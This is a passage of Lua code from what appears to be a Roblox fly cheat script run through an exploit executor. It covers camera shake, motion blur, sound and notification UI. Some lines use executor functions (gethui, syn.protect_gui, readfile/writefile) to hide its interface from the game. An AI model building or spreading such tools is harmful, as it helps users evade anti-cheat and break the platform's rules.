				if math.abs(L) < 0.0001 and (math.abs(X) < 0.0001 and math.abs(H) < 0.0001) then
					return
				end
				J.CFrame = J.CFrame * CFrame.Angles(L, X, H)
			end)
		end
		function FlyController.stopShake()
			cameraShakeState.trauma = 0
			if cameraShakeState.conn then
				cameraShakeState.conn:Disconnect()
				cameraShakeState.conn = nil
			end
		end
		local Xg = { seed = math.random(1000, 9999), conn = nil }
		function FlyController.startFpShakeLoop()
			if Xg.conn then
				return
			end
			Xg.conn = RunService.RenderStepped:Connect(function(C)
				if not flightState.flying and os.clock() > cameraShakeState.shakeUntil then
					flightState.fpShakePitch, flightState.fpShakeYaw, flightState.fpShakeRoll = 0, 0, 0
					flightState.fpShakeOffsetX, flightState.fpShakeOffsetY = 0, 0
					return
				end
				if not flightState.isFirstPerson then
					flightState.fpShakePitch, flightState.fpShakeYaw, flightState.fpShakeRoll = 0, 0, 0
					flightState.fpShakeOffsetX, flightState.fpShakeOffsetY = 0, 0
					return
				end
				local J = os.clock()
				local E = (b and b.Parent) and b.Velocity.Magnitude or 0
				local N = math.clamp((E - 40) / 260, 0, 1)
				local A = ((N * N) * 0.014) * flightState.boostShakeIntensity
				flightState.fpShakeTrauma =
					math.max(0, flightState.fpShakeTrauma - C * (2.5 + flightState.fpShakeTrauma * 3))
				local o = (flightState.fpShakeTrauma * flightState.fpShakeTrauma) * 0.09
				flightState.fpShakePitch = A * FlyController.noiseVal(J, 18, Xg.seed)
					+ o * FlyController.noiseVal(J, 22, Xg.seed + 100)
				flightState.fpShakeYaw = A * FlyController.noiseVal(J, 15, Xg.seed + 50)
					+ o * FlyController.noiseVal(J, 25, Xg.seed + 200)
				flightState.fpShakeRoll = (A * 0.4) * FlyController.noiseVal(J, 12, Xg.seed + 75)
					+ (o * 0.5) * FlyController.noiseVal(J, 20, Xg.seed + 300)
				local t = (A + o) * 1.4
				flightState.fpShakeOffsetX = t * FlyController.noiseVal(J, 16, Xg.seed + 400)
				flightState.fpShakeOffsetY = t * FlyController.noiseVal(J, 19, Xg.seed + 500)
			end)
		end
		function FlyController.stopFpShakeLoop()
			flightState.fpShakeTrauma = 0
			flightState.fpShakePitch, flightState.fpShakeYaw, flightState.fpShakeRoll = 0, 0, 0
			flightState.fpShakeOffsetX, flightState.fpShakeOffsetY = 0, 0
			if Xg.conn then
				Xg.conn:Disconnect()
				Xg.conn = nil
			end
		end
		local motionBlurState = { blur = nil, conn = nil, lastLook = Vector3.new(0, 0, -1) }
		function FlyController.createMotionBlur()
			local U = workspace.CurrentCamera
			motionBlurState.blur = Instance.new("BlurEffect")
			motionBlurState.blur.Size = 0
			motionBlurState.blur.Parent = U
		end
		function FlyController.startMotionBlurLoop()
			if not flightState.vfxEnabled then
				return
			end
			if not motionBlurState.blur then
				FlyController.createMotionBlur()
			end
			local C = 0
			motionBlurState.lastLook = workspace.CurrentCamera.CFrame.LookVector
			motionBlurState.conn = RunService.Heartbeat:Connect(function(U)
				if not flightState.flying then
					C = C * 0.85
					if motionBlurState.blur then
						motionBlurState.blur.Size = C
					end
					return
				end
				local J = workspace.CurrentCamera
				local E = J.CFrame.LookVector
				local N = ((E - motionBlurState.lastLook)).Magnitude
				motionBlurState.lastLook = E
				local A = (b and b.Parent) and b.Velocity.Magnitude or 0
				local o = math.clamp((A - 100) / 500, 0, 1) * 4
				local t = math.clamp(N * 55, 0, 5)
				local L = o + t
				local X = math.min(U * 14, 1)
				local l = math.min(U * 6, 1)
				local H = L > C and X or l
				C = C + (L - C) * H
				if motionBlurState.blur then
					motionBlurState.blur.Size = math.max(0, C)
				end
			end)
		end
		function FlyController.stopMotionBlur()
			if motionBlurState.conn then
				motionBlurState.conn:Disconnect()
				motionBlurState.conn = nil
			end
			if motionBlurState.blur and motionBlurState.blur.Parent then
				(TweenService:Create(
					motionBlurState.blur,
					TweenInfo.new(0.4, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),
					{ Size = 0 }
					)):Play()
				task.delay(0.5, function()
					pcall(function()
						motionBlurState.blur:Destroy()
					end)
					motionBlurState.blur = nil
				end)
			end
		end
		local Hg = nil
		local eg = { low = nil, high = nil, conns = {} }
		local Og = false
		local Pg = {
			{ id = "rbxassetid://6341248673", startAt = 0, endAt = nil, vol = 1 },
			{ id = "rbxassetid://9120698415", startAt = 2, endAt = 4, vol = 1.3 },
			{ id = "rbxassetid://9119382493", startAt = 0.6, endAt = 4.5, vol = 1.6 },
			{ id = "rbxassetid://114634327719464", startAt = 0, endAt = 5, vol = 2 },
		}
		function FlyController.getSoundParent()
			if not Hg or not Hg.Parent then
				Hg = Instance.new("Folder")
				Hg.Name = "IFlySounds"
				Hg.Parent = SoundService
			end
			return Hg
		end
		function FlyController.sfxVol(U)
			return (U or 1) * (flightState.sfxVolume or 1)
		end
		function FlyController.makeSoundLocal(C, J, E)
			local N = Instance.new("Sound")
			N.SoundId = C
			N.Looped = J or false
			N.Volume = E or 1
			N.Parent = FlyController.getSoundParent()
			return N
		end
		function FlyController.fadeVolume(U, C, J)
			if not U or not U.Parent then
				return
			end
			(TweenService:Create(U, TweenInfo.new(J, Enum.EasingStyle.Linear), { Volume = C })):Play()
		end
		function FlyController.createAmbientSounds()
			eg.low = FlyController.makeSoundLocal("rbxassetid://119669684568685", true, 0)
			eg.high = FlyController.makeSoundLocal("rbxassetid://139956407844683", true, 0)
			eg.low:Play()
			eg.high:Play()
		end
		local subaruFlightSound = nil
		local subaruMusicTargetVolume = nil
		local nextSubaruShakeAt = 0
		function FlyController.stopSubaruFlightMusic(keepBeatClock)
			local sound = subaruFlightSound
			subaruFlightSound = nil
			subaruMusicTargetVolume = nil
			if not keepBeatClock then
				nextSubaruShakeAt = 0
				runtime.subaruBeatStartedAt = nil
			end
			if not sound or not sound.Parent then
				return
			end
			pcall(function()
				(TweenService:Create(sound, TweenInfo.new(0.35, Enum.EasingStyle.Linear), { Volume = 0 })):Play()
			end)
			task.delay(0.4, function()
				pcall(function()
					sound:Stop()
					sound:Destroy()
				end)
			end)
		end
		function FlyController.updateSubaruFlightEffects()
			if not FlyController.isSubaruBoostActive() then
				FlyController.stopSubaruFlightMusic()
				return
			end
			if not runtime.subaruBeatStartedAt then
				runtime.subaruBeatStartedAt = os.clock()
			end
			if not flightState.sfxEnabled then
				FlyController.stopSubaruFlightMusic(true)
			else
				if not subaruFlightSound or not subaruFlightSound.Parent then
					subaruFlightSound = Instance.new("Sound")
					subaruFlightSound.Name = "HPXSubaruFlightMusic"
					subaruFlightSound.SoundId = "rbxassetid://139482077675551"
					subaruFlightSound.Looped = true
					subaruFlightSound.Volume = 0
					subaruFlightSound.Parent = SoundService
					subaruFlightSound:Play()
					runtime.subaruBeatStartedAt = os.clock()
					nextSubaruShakeAt = runtime.subaruBeatStartedAt
					subaruMusicTargetVolume = nil
				end

				local targetVolume = FlyController.sfxVol(0.45)
				if subaruMusicTargetVolume == nil or math.abs(subaruMusicTargetVolume - targetVolume) > 0.01 then
					subaruMusicTargetVolume = targetVolume
					local volumeTween = TweenService:Create(
						subaruFlightSound,
						TweenInfo.new(0.45, Enum.EasingStyle.Linear),
						{ Volume = targetVolume }
					)
					volumeTween:Play()
				end
			end

			local now = os.clock()
			if now >= nextSubaruShakeAt then
				FlyController.triggerBoostShake(1)
				nextSubaruShakeAt = now + 0.4
			end
		end
		function FlyController.cacheAllSounds()
			local U = {
				flightConfig.CRASH_SOUND_ID,
				flightConfig.NOTIFICATION_SOUND_ID,
				flightConfig.WALL_SFX_FLASHBANG,
				flightConfig.WALL_SFX_IMPACT_EXTRA,
				"rbxassetid://139482077675551",
				"rbxassetid://119669684568685",
				"rbxassetid://139956407844683",
				"rbxassetid://91992256988574",
			}
			for C, J in ipairs(Pg) do
				U[#U + 1] = J.id
			end
			local C = Instance.new("Folder")
			C.Name = "IFlySoundCache"
			C.Parent = SoundService
			local E = {}
			for U, J in ipairs(U) do
				local N, A = pcall(function()
					local U = Instance.new("Sound")
					U.SoundId = J
					U.Volume = 0
					U.Parent = C
					return U
				end)
				if N and A then
					pcall(function()
						A:Play()
					end)
					E[#E + 1] = A
				end
			end
			RunService.Heartbeat:Wait()
			for U, C in ipairs(E) do
				pcall(function()
					C:Stop()
				end)
				pcall(function()
					C:Destroy()
				end)
			end
			pcall(function()
				C:Destroy()
			end)
		end
		function FlyController.updateAmbientWind(U, C, J)
			if not eg.low or not eg.low.Parent then
				return
			end
			if not J then
				eg.low.Volume = eg.low.Volume * 0.85
				eg.high.Volume = eg.high.Volume * 0.85
				return
			end
			local E = Og and 0.2 or 1
			local N, A
			if U <= 2 then
				N = (C * 0.7) * E
				A = 0
			else
				N = math.max(0, (1 - (U - 2)) * 0.3) * E
				A = (C * 0.8) * E
			end
			local o = flightState.sfxVolume or 1
			eg.low.Volume = eg.low.Volume + (N * o - eg.low.Volume) * 0.07
			eg.high.Volume = eg.high.Volume + (A * o - eg.high.Volume) * 0.07
		end
		function FlyController.startSoundLoop()
			if not flightState.sfxEnabled then
				return
			end
			FlyController.createAmbientSounds()
			local C = RunService.Heartbeat:Connect(function()
				if not eg.low or not eg.low.Parent then
					return
				end
				if not flightState.flying then
					eg.low.Volume = eg.low.Volume * 0.88
					eg.high.Volume = eg.high.Volume * 0.88
					return
				end
				local C = (b and b.Parent) and b.Velocity.Magnitude or 0
				local N = math.clamp((C - 60) / 540, 0, 1)
				FlyController.updateAmbientWind(flightState.boostLevel, N, flightState.wasMoving)
			end)
			eg.conns[#eg.conns + 1] = C
		end
		function FlyController.stopSounds()
			FlyController.stopSubaruFlightMusic()
			for U, C in ipairs(eg.conns) do
				pcall(function()
					C:Disconnect()
				end)
			end
			eg.conns = {}
			if eg.low then
				FlyController.fadeVolume(eg.low, 0, 0.5)
				task.delay(0.6, function()
					pcall(function()
						eg.low:Stop()
						eg.low:Destroy()
					end)
					eg.low = nil
				end)
			end
			if eg.high then
				FlyController.fadeVolume(eg.high, 0, 0.5)
				task.delay(0.6, function()
					pcall(function()
						eg.high:Stop()
						eg.high:Destroy()
					end)
					eg.high = nil
				end)
			end
			if Hg then
				task.delay(1, function()
					pcall(function()
						Hg:Destroy()
					end)
					Hg = nil
				end)
			end
			Og = false
		end
		function FlyController.playBoostSound(C)
			if not flightState.sfxEnabled then
				return
			end
			local J = Pg[C]
			if not J then
				return
			end
			Og = true
			local E = FlyController.makeSoundLocal(J.id, false, 0)
			E.TimePosition = J.startAt or 0
			if C == 1 then
				E.PlaybackSpeed = 1.35
			end
			E:Play();
			(TweenService:Create(
				E,
				TweenInfo.new(0.12, Enum.EasingStyle.Linear),
				{ Volume = FlyController.sfxVol(J.vol) }
				)):Play()
			local A
			if J.endAt then
				A = J.endAt - (J.startAt or 0)
				local U = math.max(0, A - 0.2)
				task.delay(U, function()
					pcall(function()
						(TweenService:Create(E, TweenInfo.new(0.22, Enum.EasingStyle.Linear), { Volume = 0 })):Play()
						task.delay(0.25, function()
							pcall(function()
								E:Stop()
								E:Destroy()
							end)
						end)
					end)
				end)
			else
				A = 3
				E.Ended:Connect(function()
					pcall(function()
						E:Destroy()
					end)
				end)
			end
			task.delay(A, function()
				Og = false
			end)
		end
		function FlyController.playSonicBoom()
			if not flightState.sfxEnabled then
				return
			end
			local C = FlyController.makeSoundLocal("rbxasset://sounds/action_footsteps_plastic.mp3", false, 0)
			C.PlaybackSpeed = 0.3
			C:Play();
			(TweenService:Create(
				C,
				TweenInfo.new(0.08, Enum.EasingStyle.Linear),
				{ Volume = FlyController.sfxVol(0.5) }
				)):Play()
			task.delay(0.6, function()
				pcall(function()
					(TweenService:Create(C, TweenInfo.new(0.35, Enum.EasingStyle.Linear), { Volume = 0 })):Play()
					task.delay(0.4, function()
						pcall(function()
							C:Stop()
							C:Destroy()
						end)
					end)
				end)
			end)
		end
		local ug = nil
		function FlyController.createFlashGui()
			if ug then
				return
			end
			local U = Instance.new("ScreenGui")
			U.Name = "IFlyFlash"
			U.ResetOnSpawn = false
			U.IgnoreGuiInset = true
			U.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
			U.Parent = localPlayer.PlayerGui
			local C = Instance.new("Frame")
			C.Name = "Flash"
			C.Size = UDim2.new(1, 0, 1, 0)
			C.Position = UDim2.new(0, 0, 0, 0)
			C.BackgroundColor3 = Color3.new(1, 1, 1)
			C.BackgroundTransparency = 1
			C.BorderSizePixel = 0
			C.ZIndex = 10
			C.Parent = U
			ug = U
		end
		function FlyController.doFlash(C, J, E)
			if not flightState.vfxEnabled then
				return
			end
			FlyController.createFlashGui()
			local A = ug and ug:FindFirstChild("Flash")
			if not A then
				return
			end
			A.BackgroundTransparency = 1
			(TweenService:Create(
				A,
				TweenInfo.new(J, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),
				{ BackgroundTransparency = 1 - C }
				)):Play()
			task.delay(J, function()
				pcall(function()
					(TweenService:Create(
						A,
						TweenInfo.new(E, Enum.EasingStyle.Quint, Enum.EasingDirection.Out),
						{ BackgroundTransparency = 1 }
						)):Play()
				end)
			end)
		end
		function FlyController.destroyFlash()
			if ug then
				pcall(function()
					ug:Destroy()
				end)
				ug = nil
			end
		end
		function FlyController.triggerPostDecelShake(C)
			local J = math.clamp(0.7 + (C - 1) * 0.1, 0.7, 1) * flightState.boostShakeIntensity
			cameraShakeState.trauma = math.min(cameraShakeState.trauma + J, 1)
			flightState.fpShakeTrauma = math.min(flightState.fpShakeTrauma + J, 1)
			FlyController.doFlash(0.25 + (C - 1) * 0.05, 0.04, 0.35 + C * 0.05)
		end
		local Dg = nil
		local Bg = { flying = nil, loading = nil }
		local Zg = 10
		function FlyController.uiTween(U, C, J, E, A)
			local o = TweenService:Create(
				U,
				TweenInfo.new(J or 0.25, E or Enum.EasingStyle.Quint, A or Enum.EasingDirection.Out),
				C
			)
			o:Play()
			return o
		end
		function FlyController.getNotifGui()
			if Dg and Dg.Parent then
				return Dg
			end
			local U = Instance.new("ScreenGui")
			U.Name = "IFlyNotify"
			-- Keeps notifications above the menu instead of letting the panel cover them.
			U.DisplayOrder = 200
			U.ResetOnSpawn = false
			U.IgnoreGuiInset = true
			U.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
			local parented = false
			if type(gethui) == "function" then
				parented = pcall(function()
					local hui = gethui()
					assert(hui, "gethui returned no parent")
					U.Parent = hui
					assert(U.Parent == hui, "notification GUI parent rejected")
				end)
			end
			if not parented then
				parented = pcall(function()
					local playerGui = localPlayer:FindFirstChildOfClass("PlayerGui")
						or localPlayer:WaitForChild("PlayerGui", 10)
					assert(playerGui, "PlayerGui unavailable")
					U.Parent = playerGui
					assert(U.Parent == playerGui, "PlayerGui rejected notifications")
				end)
			end
			if not parented then
				parented = pcall(function()
					local coreGui = game:GetService("CoreGui")
					if syn and type(syn.protect_gui) == "function" then
						syn.protect_gui(U)
					end
					U.Parent = coreGui
					assert(U.Parent == coreGui, "CoreGui rejected notifications")
				end)
			end
			if not parented then
				U:Destroy()
				error("[Hpxfly] Nao foi possivel criar a GUI de notificacoes")
			end
			Dg = U
			return U
		end
		function FlyController.buildIconGlyph(U, C, E)
			if C == "success" then
				local C = Instance.new("Frame")
				C.Size = UDim2.new(0, 8, 0, 2.5)
				C.Position = UDim2.new(0.28, 0, 0.56, 0)
				C.AnchorPoint = Vector2.new(0, 0.5)
				C.Rotation = 45
				C.BackgroundColor3 = E
				C.BorderSizePixel = 0
				C.Parent = U;
				(Instance.new("UICorner", C)).CornerRadius = UDim.new(1, 0)
				local J = Instance.new("Frame")
				J.Size = UDim2.new(0, 14, 0, 2.5)
				J.Position = UDim2.new(0.46, 0, 0.46, 0)
				J.AnchorPoint = Vector2.new(0, 0.5)
				J.Rotation = -45
				J.BackgroundColor3 = E
				J.BorderSizePixel = 0
				J.Parent = U;
				(Instance.new("UICorner", J)).CornerRadius = UDim.new(1, 0)
			elseif C == "error" then
				local C = Instance.new("Frame")
				C.Size = UDim2.new(0, 16, 0, 2.5)
				C.Position = UDim2.new(0.5, 0, 0.5, 0)
				C.AnchorPoint = Vector2.new(0.5, 0.5)
				C.Rotation = 45
				C.BackgroundColor3 = E
				C.BorderSizePixel = 0
				C.Parent = U;
				(Instance.new("UICorner", C)).CornerRadius = UDim.new(1, 0)
				local J = Instance.new("Frame")
				J.Size = UDim2.new(0, 16, 0, 2.5)
				J.Position = UDim2.new(0.5, 0, 0.5, 0)
				J.AnchorPoint = Vector2.new(0.5, 0.5)
				J.Rotation = -45
				J.BackgroundColor3 = E
				J.BorderSizePixel = 0
				J.Parent = U;
				(Instance.new("UICorner", J)).CornerRadius = UDim.new(1, 0)
			elseif C == "loading" then
				local C = Instance.new("Frame")
				C.Size = UDim2.new(0, 18, 0, 18)
				C.Position = UDim2.new(0.5, 0, 0.5, 0)
				C.AnchorPoint = Vector2.new(0.5, 0.5)
				C.BackgroundTransparency = 1
				C.Parent = U;
				(Instance.new("UICorner", C)).CornerRadius = UDim.new(1, 0)
				local N = Instance.new("UIStroke")
				N.Color = E
				N.Thickness = 2.5
				N.Transparency = 0.15
				N.Parent = C
				local A = Instance.new("UIGradient")
				A.Transparency = NumberSequence.new({
					NumberSequenceKeypoint.new(0, 0),
					NumberSequenceKeypoint.new(0.7, 0.2),
					NumberSequenceKeypoint.new(1, 1),
				})
				A.Parent = N
				task.spawn(function()
					while C.Parent do
						A.Rotation = (os.clock() * 220) % 360
						RunService.Heartbeat:Wait()
					end
				end)
			elseif C == "reset" then
				local C = Instance.new("Frame")
				C.Size = UDim2.new(0, 16, 0, 16)
				C.Position = UDim2.new(0.5, 0, 0.5, 0)
				C.AnchorPoint = Vector2.new(0.5, 0.5)
				C.BackgroundTransparency = 1
				C.Parent = U;
				(Instance.new("UICorner", C)).CornerRadius = UDim.new(1, 0)
				local J = Instance.new("UIStroke")
				J.Color = E
				J.Thickness = 2.5
				J.Transparency = 0.1
				J.Parent = C
				local N = Instance.new("UIGradient")
				N.Rotation = 90
				N.Transparency = NumberSequence.new({
					NumberSequenceKeypoint.new(0, 0.3),
					NumberSequenceKeypoint.new(1, 1),
				})
				N.Parent = J
			else
				local C = Instance.new("Frame")
				C.Size = UDim2.new(0, 8, 0, 8)
				C.Position = UDim2.new(0.5, 0, 0.5, 0)
				C.AnchorPoint = Vector2.new(0.5, 0.5)
				C.BackgroundColor3 = E
				C.BorderSizePixel = 0
				C.Parent = U;
				(Instance.new("UICorner", C)).CornerRadius = UDim.new(1, 0)
			end
		end
		function FlyController.repositionNotifySlot(C)
			local J = Bg[C]
			if not J or not J.Parent then
				return
			end
			-- Top-right placement avoids the Roblox chat/player-list area and the bottom bar.
			local E = 26
			if C == "loading" and (Bg.flying and Bg.flying.Parent) then
				E = (E + Bg.flying.AbsoluteSize.Y) + Zg
			end
			local A = UDim2.new(1, -26, 0, E)
			J:SetAttribute("HomeY", E)
			if not J:GetAttribute("Entering") then
				FlyController.uiTween(J, { Position = A }, 0.3, Enum.EasingStyle.Quint)
			end
		end
		function FlyController.markAnnouncementRead()
			if not G then
				return
			end
			pcall(function()
				runtime.ensureSettingsFolder()
				writefile(runtime.ANNOUNCE_FILE, '{"read":true}')
			end)
		end
		function FlyController.hasReadAnnouncement()
			if not G then
				return true
			end
			local U, C = pcall(function()
				return readfile(runtime.ANNOUNCE_FILE)
			end)
			if not U or not C then
				return false
			end
			local J, E = pcall(function()
				return HttpService:JSONDecode(C)
			end)
			return J and (E and E.read == true)
		end
		runtime.guiHintShown = false
		runtime.GUI_HINT_MAX_COUNT = 3
		runtime.guiHintCountFile = "InvincibleFly_FE/gui_hint_count.json"
		function runtime.getGuiHintCount()
			if not G then
				return 0
			end
			local U, C = pcall(function()
				return readfile(runtime.guiHintCountFile)
			end)
			if not U or not C then
				return 0
			end
			local J, E = pcall(function()
				return HttpService:JSONDecode(C)
			end)
			if J and (E and type(E.count) == "number") then
				return E.count
			end
			return 0
		end
		function runtime.incrementGuiHintCount()
			if not G then
				return
			end
			local U = runtime.getGuiHintCount() + 1
			pcall(function()
				runtime.ensureSettingsFolder()
				writefile(runtime.guiHintCountFile, HttpService:JSONEncode({ count = U }))
			end)
		end
		runtime.crashHintFile = "InvincibleFly_FE/crash_hint_shown.json"
		function runtime.hasSeenCrashHint()
			if not G then
				return true
			end
			local U, C = pcall(function()
				return readfile(runtime.crashHintFile)
			end)
			if not U or not C then
				return false
			end
			local J, E = pcall(function()
				return HttpService:JSONDecode(C)
			end)
			return J and (E and E.seen == true)
		end
		function runtime.markCrashHintSeen()
			if not G then
				return
			end
			pcall(function()
				runtime.ensureSettingsFolder()
				writefile(runtime.crashHintFile, '{"seen":true}')
			end)
		end
		function FlyController.showAnnouncement(C, J, E)
			if FlyController.hasReadAnnouncement() then
				return
			end
			local N = Instance.new("ScreenGui")
			N.Name = "IFlyAnnouncement"
			N.ResetOnSpawn = false
			N.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
			N.DisplayOrder = 50
			if gethui then
				N.Parent = gethui()
			elseif syn and syn.protect_gui then
				syn.protect_gui(N)
				N.Parent = game:GetService("CoreGui")
			else
				N.Parent = game:GetService("CoreGui")
			end
			local A = Instance.new("Frame")
			A.Size = UDim2.new(1, 0, 1, 0)
			A.BackgroundColor3 = Color3.new(0, 0, 0)
			A.BackgroundTransparency = 1
			A.BorderSizePixel = 0
			A.Parent = N
			FlyController.uiTween(A, { BackgroundTransparency = 0.45 }, 0.5, Enum.EasingStyle.Sine)
			local o = Instance.new("CanvasGroup")
			o.Size = UDim2.new(0, 420, 0, 0)
			o.AutomaticSize = Enum.AutomaticSize.Y
			o.AnchorPoint = Vector2.new(0.5, 0.5)
			o.Position = UDim2.new(0.5, 0, 0.52, 0)
			o.BackgroundTransparency = 1
			o.GroupTransparency = 0
			o.BorderSizePixel = 0
			o.Parent = N
			local t = Instance.new("Frame")
			t.Size = UDim2.new(1, 0, 1, 0)
			t.AutomaticSize = Enum.AutomaticSize.Y
			t.BackgroundColor3 = Color3.fromRGB(10, 15, 30)
			t.BackgroundTransparency = 0.04
			t.BorderSizePixel = 0
			t.Parent = o;
			(Instance.new("UICorner", t)).CornerRadius = UDim.new(0, 18)
			local L = Instance.new("UIStroke")
			L.Color = Color3.fromRGB(0, 0, 255)
			L.Transparency = 0.3
			L.Thickness = 1.5
			L.Parent = t
			local X = Instance.new("Frame")
			X.Size = UDim2.new(1, 0, 0, 4)
			X.BackgroundColor3 = Color3.fromRGB(0, 0, 255)
			X.BorderSizePixel = 0
			X.Parent = t;
			(Instance.new("UICorner", X)).CornerRadius = UDim.new(0, 18)
			local l = Instance.new("UIGradient")
			l.Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0, Color3.fromRGB(0, 0, 255)),
				ColorSequenceKeypoint.new(0.5, Color3.fromRGB(0, 0, 255)),
				ColorSequenceKeypoint.new(1, Color3.fromRGB(0, 0, 255)),
			})
			l.Parent = X
			local H = Instance.new("UIPadding")
			H.PaddingLeft = UDim.new(0, 28)
			H.PaddingRight = UDim.new(0, 28)
			H.PaddingTop = UDim.new(0, 28)
			H.PaddingBottom = UDim.new(0, 24)
			H.Parent = t
			local e = Instance.new("UIListLayout")
			e.SortOrder = Enum.SortOrder.LayoutOrder
			e.Padding = UDim.new(0, 12)
			e.Parent = t
			local O = Instance.new("TextLabel")
			O.Size = UDim2.new(1, 0, 0, 14)
			O.BackgroundTransparency = 1
			O.Text = E or ""
			O.TextColor3 = Color3.fromRGB(255, 255, 255)
			O.Font = Enum.Font.GothamBold
			O.TextSize = 11
			O.TextXAlignment = Enum.TextXAlignment.Left
			O.LayoutOrder = 1
			O.Parent = t
			local P = Instance.new("TextLabel")
			P.Size = UDim2.new(1, 0, 0, 0)
			P.AutomaticSize = Enum.AutomaticSize.Y
			P.BackgroundTransparency = 1
			P.Text = C
			P.TextColor3 = Color3.fromRGB(255, 255, 255)
			P.Font = Enum.Font.GothamBold
			P.TextSize = 22
			P.TextWrapped = true
			P.TextXAlignment = Enum.TextXAlignment.Left
			P.LayoutOrder = 2
			P.Parent = t
			local u = Instance.new("Frame")
			u.Size = UDim2.new(1, 0, 0, 1)
			u.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
			u.BackgroundTransparency = 0.82
			u.BorderSizePixel = 0
			u.LayoutOrder = 3
			u.Parent = t
			local D = Instance.new("TextLabel")
			D.Size = UDim2.new(1, 0, 0, 0)
			D.AutomaticSize = Enum.AutomaticSize.Y
			D.BackgroundTransparency = 1
			D.Text = J
			D.TextColor3 = Color3.fromRGB(255, 255, 255)
			D.Font = Enum.Font.Gotham
			D.TextSize = 14
			D.TextWrapped = true
			D.LineHeight = 1.4
			D.TextXAlignment = Enum.TextXAlignment.Left
			D.LayoutOrder = 4
			D.Parent = t
			local B = Instance.new("TextButton")
			B.Size = UDim2.new(1, 0, 0, 42)
			B.BackgroundColor3 = Color3.fromRGB(0, 0, 255)
			B.BackgroundTransparency = 0.3
			B.Text = "Got it"
			B.TextColor3 = Color3.fromRGB(255, 255, 255)
			B.Font = Enum.Font.GothamBold
			B.TextSize = 13
			B.AutoButtonColor = false
			B.LayoutOrder = 5
			B.Parent = t;
			(Instance.new("UICorner", B)).CornerRadius = UDim.new(0, 12)
			B.MouseEnter:Connect(function()
				FlyController.uiTween(B, { BackgroundTransparency = 0.15 }, 0.15, Enum.EasingStyle.Sine)
			end)
			B.MouseLeave:Connect(function()
				FlyController.uiTween(B, { BackgroundTransparency = 0.3 }, 0.15, Enum.EasingStyle.Sine)
			end)
			local function Z()
				FlyController.markAnnouncementRead()
				FlyController.uiTween(A, { BackgroundTransparency = 1 }, 0.35, Enum.EasingStyle.Sine)
				FlyController.uiTween(
					o,
					{ GroupTransparency = 1, Position = UDim2.new(0.5, 0, 0.54, 0) },
					0.35,
					Enum.EasingStyle.Quint
				)
				task.delay(0.4, function()
					pcall(function()
						N:Destroy()
					end)
				end)
			end
			B.MouseButton1Click:Connect(Z)
			A.InputBegan:Connect(function(U)
				if U.UserInputType == Enum.UserInputType.MouseButton1 then
					Z()
				end
			end)
			o.Position = UDim2.new(0.5, 0, 0.56, 0)
			o.GroupTransparency = 1
			FlyController.uiTween(
				o,
				{ Position = UDim2.new(0.5, 0, 0.5, 0), GroupTransparency = 0 },
				0.45,
				Enum.EasingStyle.Back
			)
		end
		function FlyController.notify(C, E, N, A, o, L, X)
			o = o or 3
			N = N or Color3.fromRGB(0, 0, 255)
			A = A or "info"
			L = L or "flying"
			if not Bg[L] then
				L = "flying"
			end
			if flightState.sfxEnabled then
				pcall(function()
					local notificationSound = FlyController.makeSoundLocal(flightConfig.NOTIFICATION_SOUND_ID, false, 0)
					notificationSound.Volume = math.clamp((flightState.sfxVolume or 1) * 0.65, 0, 1)
					notificationSound:Play()
					task.delay(1.5, function()
						pcall(function()
							notificationSound:Stop()
							notificationSound:Destroy()
						end)
					end)
				end)
			end
			local l = FlyController.getNotifGui()
			if Bg[L] and Bg[L].Parent then
				local C = Bg[L]
				Bg[L] = nil
				pcall(function()
					FlyController.uiTween(C, {
						Position = C.Position + UDim2.new(0, C.AbsoluteSize.X + 40, 0, 0),
						GroupTransparency = 1,
					}, 0.22, Enum.EasingStyle.Quint, Enum.EasingDirection.In)
				end)
				task.delay(0.26, function()
					pcall(function()
						C:Destroy()
					end)
				end)
			end
			local H, e = 280, 430
			local O, P, u, D = 14, 12, 16, 12
			local B, Z = 34, 12
			local F = (O + B) + Z
			local v = (e - F) - u
			local q = (TextService:GetTextSize(C, 16, Enum.Font.GothamBold, Vector2.new(v, math.huge))).X
			local h = 0
			if E and E ~= "" then
				h = (TextService:GetTextSize(E, 13, Enum.Font.Gotham, Vector2.new(v, math.huge))).X
			end
			local W = (F + math.max(q, h)) + u
			local c = math.clamp(W, H, e)
			local f = Instance.new("CanvasGroup")
			f.Size = UDim2.new(0, c, 0, 0)
			f.AutomaticSize = Enum.AutomaticSize.Y
			f.Position = UDim2.new(1, c + 32, 0, 26)
			f.AnchorPoint = Vector2.new(1, 0)
			f.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
			f.BackgroundTransparency = 0
			f.GroupTransparency = 1
			f.BorderSizePixel = 0
			f.Parent = l
			f:SetAttribute("Entering", true)
			Bg[L] = f;
			(Instance.new("UICorner", f)).CornerRadius = UDim.new(0, 18)
			local y = Instance.new("UIStroke")
			y.Color = Color3.new(1, 1, 1)
			y.Transparency = 0.3
			y.Thickness = 1.3
			y.Parent = f
			local w = Instance.new("UIGradient")
			w.Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0, Color3.fromRGB(0, 0, 255)),
				ColorSequenceKeypoint.new(0.25, Color3.fromRGB(255, 255, 255)),
				ColorSequenceKeypoint.new(0.5, Color3.fromRGB(0, 0, 255)),
				ColorSequenceKeypoint.new(0.75, Color3.fromRGB(255, 255, 255)),
				ColorSequenceKeypoint.new(1, Color3.fromRGB(0, 0, 255)),
			})
			w.Parent = y
			local Y = Instance.new("UIGradient")
			Y.Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 255, 255)),
				ColorSequenceKeypoint.new(0.5, Color3.fromRGB(255, 255, 255)),
				ColorSequenceKeypoint.new(1, Color3.fromRGB(225, 225, 230)),
			})
			Y.Rotation = 105
			Y.Parent = f
			local V = Instance.new("Frame")
			V.Size = UDim2.new(0, B, 0, B)
			V.Position = UDim2.new(0, O, 0, P)
			V.BackgroundColor3 = N
			V.BackgroundTransparency = 0.78
			V.Parent = f;
			(Instance.new("UICorner", V)).CornerRadius = UDim.new(1, 0)
			local Q = Instance.new("UIStroke")
			Q.Color = N
			Q.Transparency = 0.35
			Q.Thickness = 1.3
			Q.Parent = V
			FlyController.buildIconGlyph(V, A, N)
			local r = Instance.new("Frame")
			r.Size = UDim2.new(1, -(F + u), 0, 0)
